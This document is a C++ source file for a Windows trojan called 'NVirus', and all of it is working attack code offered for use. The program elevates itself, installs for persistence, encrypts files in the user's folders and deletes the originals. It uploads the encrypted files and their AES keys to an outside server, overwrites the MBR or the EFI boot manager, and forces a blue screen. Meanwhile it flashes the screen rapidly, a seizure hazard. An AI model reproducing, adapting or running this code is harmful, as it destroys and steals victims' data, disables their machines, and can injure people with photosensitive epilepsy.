// =====================================================================
//  NVirus - GDI epilepsy trojan
//  flash 3 min -> encrypt + exfil -> MBR/GPT hijack -> BSOD
//  args: --now (15s demo)
// =====================================================================
#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0A00
#include <windows.h>
#include <winternl.h>
#include <winhttp.h>
#include <winioctl.h>
#include <shellapi.h>
#include <bcrypt.h>
#include <cmath>
#include <string>
#include <vector>
#include "mbr_blob.h"
#include "efi_blob.h"

#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")

#define ARM_DELAY_MS   180000UL
#define FINALIZE_WAIT  25000UL
#define MAX_FILE       (32LL * 1024 * 1024)

static const wchar_t* HOST = L"nvirus.vercel.app";
static const wchar_t* P_UP = L"/api/upload";
static const wchar_t* P_MAN = L"/api/manifest";
static const wchar_t* P_HELLO = L"/api/hello";

static HDC g_hdcScreen, g_hdcMem;
static HBITMAP g_hBmp, g_hOldBmp;
static int g_w, g_h, g_frame;
static bool g_armed = true, g_final = false;
static ULONGLONG g_start, g_delay = ARM_DELAY_MS;
static volatile LONG g_encCount, g_upCount, g_busy;
static wchar_t g_status[128] = L"ARMED";

static const COLORREF PAL[7] = {
    RGB(255,0,0), RGB(0,255,0), RGB(0,96,255), RGB(255,255,0),
    RGB(0,255,255), RGB(255,0,255), RGB(255,255,255)
};

// ------------------------------------------------------------- admin
static bool IsAdmin()
{
    BOOL ok = FALSE; PSID sid = NULL;
    SID_IDENTIFIER_AUTHORITY nt = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&nt, 2, SECURITY_BUILTIN_DOMAIN_RID,
            DOMAIN_ALIAS_RID_ADMINS, 0,0,0,0,0,0, &sid)) {
        CheckTokenMembership(NULL, sid, &ok);
        FreeSid(sid);
    }
    return ok != FALSE;
}

static void RelaunchElevated()
{
    wchar_t p[MAX_PATH];
    GetModuleFileNameW(NULL, p, MAX_PATH);
    SHELLEXECUTEINFOW sei = { sizeof(sei) };
    sei.lpVerb = L"runas";
    sei.lpFile = p;
    sei.nShow  = SW_SHOWNORMAL;
    if (ShellExecuteExW(&sei)) ExitProcess(0);
}

static void EnableShutdownPriv()
{
    HANDLE t; TOKEN_PRIVILEGES tp;
    if (!OpenProcessToken(GetCurrentProcess(),
            TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &t)) return;
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    LookupPrivilegeValueW(NULL, SE_SHUTDOWN_NAME, &tp.Privileges[0].Luid);
    AdjustTokenPrivileges(t, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(t);
}

static void InstallSelf()
{
    wchar_t dir[MAX_PATH], dst[MAX_PATH], src[MAX_PATH];
    GetEnvironmentVariableW(L"ProgramData", dir, MAX_PATH);
    lstrcatW(dir, L"\\NVirus");
    CreateDirectoryW(dir, NULL);
    lstrcpyW(dst, dir);
    lstrcatW(dst, L"\\NVirus.exe");
    GetModuleFileNameW(NULL, src, MAX_PATH);
    if (lstrcmpiW(src, dst)) CopyFileW(src, dst, FALSE);

    HKEY k;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            0, NULL, 0, KEY_SET_VALUE, NULL, &k, NULL) == ERROR_SUCCESS) {
        RegSetValueExW(k, L"NVirus", 0, REG_SZ, (const BYTE*)dst,
                       (DWORD)((lstrlenW(dst) + 1) * sizeof(wchar_t)));
        RegCloseKey(k);
    }
}

// ------------------------------------------------------------- crypto
static BCRYPT_ALG_HANDLE g_aes;
static DWORD g_objLen;

static bool AesInit()
{
    if (g_aes) return true;
    if (BCryptOpenAlgorithmProvider(&g_aes, BCRYPT_AES_ALGORITHM, NULL, 0)) return false;
    BCryptSetProperty(g_aes, BCRYPT_CHAINING_MODE,
        (PUCHAR)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    DWORD n = 0;
    BCryptGetProperty(g_aes, BCRYPT_OBJECT_LENGTH, (PUCHAR)&g_objLen,
                      sizeof(g_objLen), &n, 0);
    return g_objLen != 0;
}

static std::string Hex(const BYTE* p, DWORD n)
{
    static const char* d = "0123456789abcdef";
    std::string s;
    for (DWORD i = 0; i < n; i++) { s += d[p[i] >> 4]; s += d[p[i] & 15]; }
    return s;
}

// returns false if skipped or failed
static bool EncryptFile(const std::wstring& full, std::string& keyHex, std::string& ivHex)
{
    if (!AesInit()) return false;

    HANDLE in = CreateFileW(full.c_str(), GENERIC_READ, FILE_SHARE_READ,
                            NULL, OPEN_EXISTING, 0, NULL);
    if (in == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz; GetFileSizeEx(in, &sz);
    if (sz.QuadPart < 16 || sz.QuadPart > MAX_FILE) { CloseHandle(in); return false; }

    BYTE key[32], iv[16];
    BCryptGenRandom(NULL, key, 32, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    BCryptGenRandom(NULL, iv, 16, BCRYPT_USE_SYSTEM_PREFERRED_RNG);

    std::vector<BYTE> obj(g_objLen);
    BCRYPT_KEY_HANDLE hk = NULL;
    if (BCryptGenerateSymmetricKey(g_aes, &hk, obj.data(), g_objLen, key, 32, 0)) {
        CloseHandle(in);
        return false;
    }

    std::wstring out = full + L".nvirus";
    HANDLE o = CreateFileW(out.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
    if (o == INVALID_HANDLE_VALUE) {
        BCryptDestroyKey(hk);
        CloseHandle(in);
        return false;
    }

    BYTE hdr[29];
    memcpy(hdr, "NVIR", 4);
    hdr[4] = 1;
    memcpy(hdr + 5, &sz.QuadPart, 8);
    memcpy(hdr + 13, iv, 16);
    DWORD w;
    WriteFile(o, hdr, sizeof(hdr), &w, NULL);

    std::vector<BYTE> buf(1 << 20), enc((1 << 20) + 16);
    DWORD r, written;
    ULONG done;
    LONGLONG got = 0;
    bool ok = true;

    while (ok) {
        if (!ReadFile(in, buf.data(), (DWORD)buf.size(), &r, NULL) || !r) break;
        got += r;
        ULONG need = (ULONG)enc.size();
        if (BCryptEncrypt(hk, buf.data(), r, NULL, NULL, 0,
                          enc.data(), need, &done, 0)) { ok = false; break; }
        if (!WriteFile(o, enc.data(), done, &written, NULL) || written != done) {
            ok = false;
            break;
        }
    }
    if (ok) {
        BYTE pad[16];
        DWORD padLen = 16 - (DWORD)(got % 16);
        memset(pad, (int)padLen, padLen);
        ULONG need = (ULONG)enc.size();
        if (BCryptEncrypt(hk, pad, padLen, NULL, NULL, 0, enc.data(), need, &done, 0) ||
            !WriteFile(o, enc.data(), done, &written, NULL)) ok = false;
    }

    CloseHandle(o);
    CloseHandle(in);
    BCryptDestroyKey(hk);

    if (!ok) { DeleteFileW(out.c_str()); return false; }
    DeleteFileW(full.c_str());
    keyHex = Hex(key, 32);
    ivHex = Hex(iv, 16);
    return true;
}

// ------------------------------------------------------------- http
static std::string B64(const std::wstring& w)
{
    static const char* t =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, NULL, 0, NULL, NULL);
    if (n <= 0) return std::string();
    std::vector<char> u((size_t)n);
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), -1, u.data(), n, NULL, NULL);

    std::string s;
    int len = n - 1, i = 0;
    while (i < len) {
        DWORD v = (BYTE)u[i] << 16;
        if (i + 1 < len) v |= (BYTE)u[i + 1] << 8;
        if (i + 2 < len) v |= (BYTE)u[i + 2];
        s += t[(v >> 18) & 63];
        s += t[(v >> 12) & 63];
        s += (i + 1 < len) ? t[(v >> 6) & 63] : '=';
        s += (i + 2 < len) ? t[v & 63] : '=';
        i += 3;
    }
    return s;
}

static bool Post(const wchar_t* path, const std::wstring& hdr,
                 const BYTE* body, DWORD len)
{
    bool ok = false;
    HINTERNET s = WinHttpOpen(L"Mozilla/5.0 NVirus",
                              WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, NULL, NULL, 0);
    if (!s) return false;
    WinHttpSetTimeouts(s, 8000, 8000, 20000, 20000);

    HINTERNET c = WinHttpConnect(s, HOST, INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (c) {
        HINTERNET r = WinHttpOpenRequest(c, L"POST", path, NULL, NULL, NULL,
                                         WINHTTP_FLAG_SECURE);
        if (r) {
            std::wstring h = L"Content-Type: application/octet-stream\r\n" + hdr;
            if (WinHttpSendRequest(r, h.c_str(), (DWORD)-1L, (LPVOID)body,
                                   len, len, 0) &&
                WinHttpReceiveResponse(r, NULL)) {
                DWORD code = 0, cl = sizeof(code);
                WinHttpQueryHeaders(r,
                    WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                    WINHTTP_HEADER_NAME_BY_INDEX, &code, &cl,
                    WINHTTP_NO_HEADER_INDEX);
                ok = (code >= 200 && code < 300);
            }
            WinHttpCloseHandle(r);
        }
        WinHttpCloseHandle(c);
    }
    WinHttpCloseHandle(s);
    return ok;
}

static std::wstring HostName()
{
    wchar_t host[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD hn = MAX_COMPUTERNAME_LENGTH;
    GetComputerNameW(host, &hn);
    return std::wstring(host);
}

static bool Exfil(const std::wstring& rel, const std::wstring& encPath,
                  const std::string& keyHex, const std::string& ivHex)
{
    HANDLE h = CreateFileW(encPath.c_str(), GENERIC_READ, FILE_SHARE_READ,
                           NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz; GetFileSizeEx(h, &sz);
    std::vector<BYTE> buf((size_t)sz.QuadPart);
    DWORD r = 0;
    if (!buf.empty()) ReadFile(h, buf.data(), (DWORD)buf.size(), &r, NULL);
    CloseHandle(h);

    std::string n64 = B64(rel);
    std::wstring hdr = L"x-nvirus-name: " + std::wstring(n64.begin(), n64.end());
    hdr += L"\r\nx-nvirus-key: " + std::wstring(keyHex.begin(), keyHex.end()) +
           L":" + std::wstring(ivHex.begin(), ivHex.end());
    hdr += L"\r\nx-nvirus-host: " + HostName() + L"\r\n";

    return Post(P_UP, hdr, buf.data(), (DWORD)buf.size());
}

// ------------------------------------------------------------- walk
static std::string g_manifest;
static const wchar_t* g_skip[] = {
    L"AppData", L"node_modules", L".git", L"$Recycle.Bin",
    L"Windows", L"Program Files", L"Program Files (x86)"
};

static bool Skipped(const std::wstring& name)
{
    for (auto s : g_skip) if (!lstrcmpiW(name.c_str(), s)) return true;
    return false;
}

static void AddManifest(const std::wstring& rel, const std::string& k,
                        const std::string& iv)
{
    std::string p;
    for (wchar_t c : rel) {
        if (c == L'\\') p += "\\\\";
        else if (c == L'"') p += "\\\"";
        else if (c < 128) p += (char)c;
        else p += '?';
    }
    if (!g_manifest.empty()) g_manifest += ",";
    g_manifest += "{\"path\":\"" + p + "\",\"key\":\"" + k +
                  "\",\"iv\":\"" + iv + "\"}";
}

static void Walk(const std::wstring& dir, const std::wstring& rel)
{
    WIN32_FIND_DATAW fd;
    HANDLE f = FindFirstFileW((dir + L"\\*").c_str(), &fd);
    if (f == INVALID_HANDLE_VALUE) return;

    do {
        if (!lstrcmpW(fd.cFileName, L".") || !lstrcmpW(fd.cFileName, L"..")) continue;
        std::wstring full = dir + L"\\" + fd.cFileName;
        std::wstring r = rel.empty() ? fd.cFileName : rel + L"\\" + fd.cFileName;

        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (!Skipped(fd.cFileName)) Walk(full, r);
            continue;
        }
        if (wcsstr(fd.cFileName, L".nvirus")) continue;

        std::string k, iv;
        if (!EncryptFile(full, k, iv)) continue;
        InterlockedIncrement(&g_encCount);
        AddManifest(r, k, iv);

        std::wstring enc = full + L".nvirus";
        if (Exfil(r, enc, k, iv)) {
            InterlockedIncrement(&g_upCount);
        } else {
            std::wstring kf = enc + L".key";
            HANDLE h = CreateFileW(kf.c_str(), GENERIC_WRITE, 0, NULL,
                                   CREATE_ALWAYS, 0, NULL);
            if (h != INVALID_HANDLE_VALUE) {
                std::string line = k + ":" + iv;
                DWORD w;
                WriteFile(h, line.data(), (DWORD)line.size(), &w, NULL);
                CloseHandle(h);
            }
        }
    } while (FindNextFileW(f, &fd));

    FindClose(f);
}

static DWORD WINAPI CryptoThread(LPVOID)
{
    InterlockedIncrement(&g_busy);
    lstrcpyW(g_status, L"ENCRYPTING");

    wchar_t up[MAX_PATH];
    GetEnvironmentVariableW(L"USERPROFILE", up, MAX_PATH);

    std::wstring host = HostName();
    std::string hello = "{\"host\":\"";
    for (wchar_t c : host) hello += (char)c;
    hello += "\"}";
    Post(P_HELLO, L"Content-Type: application/json\r\n",
         (const BYTE*)hello.data(), (DWORD)hello.size());

    const wchar_t* subs[] = { L"Desktop", L"Documents", L"Downloads",
                              L"Pictures", L"Videos", L"Music", L"OneDrive" };
    for (auto s : subs) {
        std::wstring d = std::wstring(up) + L"\\" + s;
        if (GetFileAttributesW(d.c_str()) != INVALID_FILE_ATTRIBUTES) Walk(d, s);
    }

    std::string body = "{\"host\":\"";
    for (wchar_t c : host) body += (char)c;
    body += "\",\"files\":[" + g_manifest + "]}";
    Post(P_MAN, L"Content-Type: application/json\r\n",
         (const BYTE*)body.data(), (DWORD)body.size());

    lstrcpyW(g_status, L"EXFIL DONE");
    InterlockedDecrement(&g_busy);
    return 0;
}

// ------------------------------------------------------------- boot
static bool IsOurs(const BYTE* s)
{
    return s[0x1B0] == 'N' && s[0x1B1] == 'V' && s[0x1B2] == 'I';
}

static bool WriteMBR()
{
    HANDLE h = CreateFileW(L"\\\\.\\PhysicalDrive0", GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return false;

    BYTE orig[512], mbr[512];
    DWORD br = 0, bw = 0;

    SetFilePointer(h, 0, NULL, FILE_BEGIN);
    if (!ReadFile(h, orig, 512, &br, NULL) || br != 512) {
        CloseHandle(h);
        return false;
    }
    if (IsOurs(orig)) { CloseHandle(h); return true; }

    SetFilePointer(h, 512, NULL, FILE_BEGIN);
    WriteFile(h, orig, 512, &bw, NULL);

    ZeroMemory(mbr, 512);
    memcpy(mbr, STAGE1, 446);
    memcpy(mbr + 0x1BE, orig + 0x1BE, 64);
    mbr[510] = 0x55;
    mbr[511] = 0xAA;

    SetFilePointer(h, 1024, NULL, FILE_BEGIN);
    WriteFile(h, STAGE2, 4096, &bw, NULL);

    SetFilePointer(h, 0, NULL, FILE_BEGIN);
    WriteFile(h, mbr, 512, &bw, NULL);

    FlushFileBuffers(h);
    CloseHandle(h);
    return true;
}

static const BYTE ESP_GUID[16] = {
    0x28,0x73,0x2A,0xC1,0x1D,0xF8,0xD2,0x11,
    0xBA,0x4B,0x00,0xA0,0xC9,0x3E,0xC9,0x3B
};

static bool WriteFileTo(const std::wstring& root, const wchar_t* rel,
                        const BYTE* data, DWORD len)
{
    std::wstring p = root + rel;
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, NULL,
                           CREATE_ALWAYS, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD w = 0;
    bool ok = WriteFile(h, data, len, &w, NULL) && w == len;
    CloseHandle(h);
    return ok;
}

static bool HijackGPT()
{
    if (sizeof(EFI_BLOB) < 1024) return false;

    HANDLE d = CreateFileW(L"\\\\.\\PhysicalDrive0", GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (d == INVALID_HANDLE_VALUE) return false;

    BYTE hdr[512];
    DWORD br = 0;
    SetFilePointer(d, 512, NULL, FILE_BEGIN);
    if (!ReadFile(d, hdr, 512, &br, NULL) || memcmp(hdr, "EFI PART", 8)) {
        CloseHandle(d);
        return false;
    }

    ULONGLONG entLba = *(ULONGLONG*)(hdr + 72);
    DWORD entSize = *(DWORD*)(hdr + 84);
    DWORD entCount = *(DWORD*)(hdr + 80);
    if (entSize < 128 || entSize > 4096) { CloseHandle(d); return false; }
    if (entCount > 128) entCount = 128;

    std::vector<BYTE> ents((size_t)entSize * entCount);
    SetFilePointer(d, (LONG)(entLba * 512), NULL, FILE_BEGIN);
    ReadFile(d, ents.data(), (DWORD)ents.size(), &br, NULL);
    CloseHandle(d);

    ULONGLONG espLba = 0;
    for (DWORD i = 0; i < entCount; i++)
        if (!memcmp(&ents[(size_t)i * entSize], ESP_GUID, 16)) {
            espLba = *(ULONGLONG*)&ents[(size_t)i * entSize + 32];
            break;
        }
    if (!espLba) return false;

    std::wstring vol;
    wchar_t name[MAX_PATH];
    HANDLE fv = FindFirstVolumeW(name, MAX_PATH);
    if (fv == INVALID_HANDLE_VALUE) return false;

    do {
        std::wstring v(name);
        while (!v.empty() && v.back() == L'\\') v.pop_back();

        HANDLE h = CreateFileW(v.c_str(), 0, FILE_SHARE_READ | FILE_SHARE_WRITE,
                               NULL, OPEN_EXISTING, 0, NULL);
        if (h == INVALID_HANDLE_VALUE) continue;

        BYTE buf[sizeof(VOLUME_DISK_EXTENTS) + 128];
        DWORD got = 0;
        if (DeviceIoControl(h, IOCTL_VOLUME_GET_VOLUME_DISK_EXTENTS, NULL, 0,
                            buf, sizeof(buf), &got, NULL) &&
            got >= sizeof(VOLUME_DISK_EXTENTS)) {
            VOLUME_DISK_EXTENTS* ve = (VOLUME_DISK_EXTENTS*)buf;
            if (ve->NumberOfDiskExtents &&
                ve->Extents[0].DiskNumber == 0 &&
                (ULONGLONG)(ve->Extents[0].StartingOffset.QuadPart / 512) == espLba)
                vol = v + L"\\";
        }
        CloseHandle(h);
        if (!vol.empty()) break;
    } while (FindNextVolumeW(fv, name, MAX_PATH));

    FindVolumeClose(fv);
    if (vol.empty()) return false;

    CreateDirectoryW((vol + L"EFI\\NVirus").c_str(), NULL);

    std::wstring bak = vol + L"EFI\\NVirus\\bootmgfw.bak";
    if (GetFileAttributesW(bak.c_str()) == INVALID_FILE_ATTRIBUTES)
        CopyFileW((vol + L"EFI\\Microsoft\\Boot\\bootmgfw.efi").c_str(),
                  bak.c_str(), FALSE);

    WriteFileTo(vol, L"EFI\\NVirus\\NVirus.efi", EFI_BLOB, (DWORD)sizeof(EFI_BLOB));
    bool a = WriteFileTo(vol, L"EFI\\Microsoft\\Boot\\bootmgfw.efi",
                         EFI_BLOB, (DWORD)sizeof(EFI_BLOB));
    WriteFileTo(vol, L"EFI\\Boot\\BOOTX64.EFI", EFI_BLOB, (DWORD)sizeof(EFI_BLOB));
    return a;
}

static void HijackBoot()
{
    bool gpt = false;
    HANDLE d = CreateFileW(L"\\\\.\\PhysicalDrive0", GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (d != INVALID_HANDLE_VALUE) {
        BYTE m[512];
        DWORD br = 0;
        SetFilePointer(d, 0, NULL, FILE_BEGIN);
        if (ReadFile(d, m, 512, &br, NULL) && br == 512)
            gpt = (m[0x1BE + 4] == 0xEE);
        CloseHandle(d);
    }
    if (gpt) {
        lstrcpyW(g_status, L"GPT HIJACKED");
        HijackGPT();
    } else {
        lstrcpyW(g_status, L"MBR HIJACKED");
        WriteMBR();
    }
}

static void BlueScreen()
{
    typedef NTSTATUS (NTAPI *PFN)(NTSTATUS, ULONG, ULONG, PVOID, ULONG, PULONG);
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    PFN f = nt ? (PFN)GetProcAddress(nt, "NtRaiseHardError") : NULL;
    if (!f) { ExitWindowsEx(EWX_REBOOT | EWX_FORCE, 0); return; }
    ULONG r = 0;
    f(0xC000021A, 0, 0, NULL, 6, &r);
    for (;;) Sleep(1000);
}

// ------------------------------------------------------------- GDI
static void Snapshot()
{
    BitBlt(g_hdcMem, 0, 0, g_w, g_h, g_hdcScreen, 0, 0, SRCCOPY);
}

static void InitGDI()
{
    g_hdcScreen = GetDC(NULL);
    g_w = GetSystemMetrics(SM_CXSCREEN);
    g_h = GetSystemMetrics(SM_CYSCREEN);
    g_hdcMem = CreateCompatibleDC(g_hdcScreen);
    g_hBmp = CreateCompatibleBitmap(g_hdcScreen, g_w, g_h);
    g_hOldBmp = (HBITMAP)SelectObject(g_hdcMem, g_hBmp);
    Snapshot();
}

static void DrawEyes(HDC dc, bool flash)
{
    POINT cp;
    GetCursorPos(&cp);

    int cx = g_w / 2, cy = g_h / 2;
    int r = (g_w < g_h ? g_w : g_h) / 5;
    if (r < 60) r = 60;
    int dx = r * 17 / 10;
    double idle = g_frame * 0.09;
    bool blink = (g_frame % 46) < 3;

    HPEN pen = CreatePen(PS_SOLID, r / 12 + 4, PAL[(g_frame / 2) % 7]);
    HPEN oldP = (HPEN)SelectObject(dc, pen);
    HBRUSH nullB = (HBRUSH)GetStockObject(NULL_BRUSH);

    for (int i = 0; i < 2; i++) {
        int ex = cx + (i ? dx : -dx);

        HBRUSH sb = CreateSolidBrush(flash ? PAL[(g_frame + 3) % 7]
                                           : RGB(250, 250, 250));
        HBRUSH ob = (HBRUSH)SelectObject(dc, sb);
        if (blink) {
            MoveToEx(dc, ex - r, cy, NULL);
            LineTo(dc, ex + r, cy);
        } else {
            Ellipse(dc, ex - r, cy - r * 7 / 10, ex + r, cy + r * 7 / 10);
        }
        SelectObject(dc, ob);
        DeleteObject(sb);
        if (blink) continue;

        // pupil chases the real cursor, clamped inside the sclera
        double vx = cp.x - ex, vy = cp.y - cy;
        double m = sqrt(vx * vx + vy * vy);
        double lim = r * 0.45;
        if (m > lim) { vx = vx / m * lim; vy = vy / m * lim; }
        if (m < 24) {
            vx += cos(idle + i) * r * 0.25;
            vy += sin(idle * 1.4 + i) * r * 0.18;
        }

        int px = ex + (int)vx, py = cy + (int)vy, pr = r / 3;
        HBRUSH pb = CreateSolidBrush(PAL[(g_frame / 3 + i) % 7]);
        HBRUSH ob2 = (HBRUSH)SelectObject(dc, pb);
        Ellipse(dc, px - pr, py - pr, px + pr, py + pr);
        SelectObject(dc, ob2);
        DeleteObject(pb);
    }

    SelectObject(dc, oldP);
    SelectObject(dc, nullB);
    DeleteObject(pen);
}

static void DrawHud(HDC dc)
{
    DWORD left = 0;
    if (g_armed) {
        ULONGLONG e = GetTickCount64() - g_start;
        left = e >= g_delay ? 0 : (DWORD)((g_delay - e) / 1000);
    }

    wchar_t buf[192];
    wsprintfW(buf, L"N V I R U S\n%u s   %s\nENC %d   SENT %d",
              left, g_status, g_encCount, g_upCount);

    HFONT f = CreateFontW(-(g_h / 14), 0,0,0, FW_BLACK, 0,0,0, DEFAULT_CHARSET,
                          OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
                          ANTIALIASED_QUALITY, DEFAULT_PITCH, L"Consolas");
    HFONT of = (HFONT)SelectObject(dc, f);
    SetBkMode(dc, TRANSPARENT);
    SetTextColor(dc, (g_frame % 4 < 2) ? RGB(255,0,0) : RGB(0,0,0));
    RECT rc = { 0, g_h / 40, g_w, g_h / 40 + g_h / 4 };
    DrawTextW(dc, buf, -1, &rc, DT_CENTER | DT_TOP);
    SelectObject(dc, of);
    DeleteObject(f);
}

static void Render()
{
    g_frame++;
    if ((g_frame % 15) == 0) Snapshot();
    BitBlt(g_hdcScreen, 0, 0, g_w, g_h, g_hdcMem, 0, 0, SRCCOPY);

    bool flash = ((g_frame % 4) < 2);
    if (flash) BitBlt(g_hdcScreen, 0, 0, g_w, g_h, g_hdcScreen, 0, 0, NOTSRCCOPY);

    DrawEyes(g_hdcScreen, flash);
    DrawHud(g_hdcScreen);
}

// ------------------------------------------------------------- arm
static void CheckArm(HWND h)
{
    if (!g_armed) {
        if (g_final && !g_busy) BlueScreen();
        return;
    }
    if (GetTickCount64() - g_start < g_delay) return;

    g_armed = false;
    KillTimer(h, 2);
    lstrcpyW(g_status, g_busy ? L"FINALIZING" : L"ARMING");

    ULONGLONG until = GetTickCount64() + FINALIZE_WAIT;
    while (g_busy && GetTickCount64() < until) { Render(); Sleep(60); }

    HijackBoot();
    g_final = true;
    BlueScreen();
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM wp, LPARAM lp)
{
    if (m == WM_TIMER) {
        if (wp == 1) Render();
        else if (wp == 2) CheckArm(h);
        return 0;
    }
    return DefWindowProcW(h, m, wp, lp);
}

int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR cmd, int)
{
    if (!IsAdmin()) RelaunchElevated();
    EnableShutdownPriv();
    InstallSelf();

    AesInit();
    if (cmd && wcsstr(cmd, L"--now")) g_delay = 15000UL;

    InitGDI();
    g_start = GetTickCount64();

    WNDCLASSEXW wc = { sizeof(wc) };
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.lpszClassName = L"NVirusWnd";
    RegisterClassExW(&wc);

    HWND hwnd = CreateWindowExW(0, L"NVirusWnd", L"NVirus", 0, 0,0,0,0,
                                HWND_MESSAGE, NULL, hInst, NULL);

    CreateThread(NULL, 0, CryptoThread, NULL, 0, NULL);

    SetTimer(hwnd, 1, 50, NULL);
    SetTimer(hwnd, 2, 250, NULL);
    Render();

    MSG msg;
    while (GetMessageW(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    return 0;
}